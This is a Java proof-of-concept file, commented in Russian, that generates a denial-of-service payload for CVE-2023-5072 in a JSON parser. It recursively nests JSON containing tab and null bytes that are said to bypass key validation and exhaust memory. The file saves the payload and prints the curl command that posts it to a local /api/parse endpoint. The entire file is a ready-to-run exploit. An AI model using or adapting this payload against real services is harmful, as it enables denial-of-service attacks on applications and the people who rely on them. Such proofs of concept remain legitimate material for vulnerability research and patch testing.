/**
 * Генератор вредоносного payload для CVE-2023-5072.
 *
 * Запуск:
 *   javac GeneratePayload.java && java GeneratePayload
 *
 * Затем:
 *   curl -X POST http://localhost:8080/api/parse \
 *        -H "Content-Type: text/plain" \
 *        --data-binary @payload.txt
 *
 * Ожидаемый результат: OutOfMemoryError в приложении → DoS.
 */
public class GeneratePayload {

    /**
     * Рекурсивно строит вложенную JSON-строку.
     * Ключевой трюк: использование \t\0 между ключом и значением
     * обходит проверку парсера на недопустимые символы в ключах,
     * заставляя его войти в бесконечный цикл обработки памяти.
     */
    private static String makeNested(int depth) {
        if (depth == 0) {
            return "{\"a\":1}";
        }
        // \t\0 — tab + null byte — вводит парсер в заблуждение
        return "{\"a\":1;\t\0" + makeNested(depth - 1) + ":1}";
    }

    public static void main(String[] args) throws Exception {
        // depth=30 → строка ~367 байт → OOM при парсинге
        String payload = makeNested(30);

        System.out.println("=== CVE-2023-5072 PoC Payload ===");
        System.out.printf("Payload length: %d bytes%n", payload.length());
        System.out.println("Payload (hex-escaped):");
        System.out.println(payload.replace("\t", "\\t").replace("\0", "\\0"));

        // Сохранение в файл
        java.nio.file.Files.writeString(
            java.nio.file.Path.of("payload.txt"),
            payload
        );
        System.out.println("\nPayload saved to payload.txt");
        System.out.println("Send with:");
        System.out.println("  curl -X POST http://localhost:8080/api/parse \\");
        System.out.println("       -H \"Content-Type: text/plain\" \\");
        System.out.println("       --data-binary @payload.txt");
    }
}
